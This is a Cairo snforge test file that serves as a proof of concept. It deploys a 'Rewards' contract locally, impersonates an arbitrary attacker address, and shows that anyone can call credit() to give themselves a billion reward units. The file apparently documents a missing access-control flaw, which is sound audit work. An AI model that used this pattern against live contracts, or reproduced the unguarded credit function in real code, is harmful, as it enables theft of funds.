use snforge_std::{ContractClassTrait, DeclareResultTrait, declare, start_cheat_caller_address};
use starknet::syscalls::call_contract_syscall;
use starknet::ContractAddress;

#[starknet::interface]
trait IRewardsRaw<T> { fn credit(ref self: T, account: ContractAddress, amount: u128); fn rewards_of(self: @T, account: ContractAddress) -> u128; }

#[test]
fn poc_anyone_credits_rewards() {
    let (addr, _) = declare("Rewards").unwrap().contract_class().deploy(@array![0x4b1d]).unwrap();
    let r = IRewardsRawDispatcher { contract_address: addr };
    let attacker: ContractAddress = 0xbad.try_into().unwrap();
    start_cheat_caller_address(addr, attacker);
    r.credit(attacker, 1000000000);
    assert(r.rewards_of(attacker) == 1000000000, 'credit failed');
}
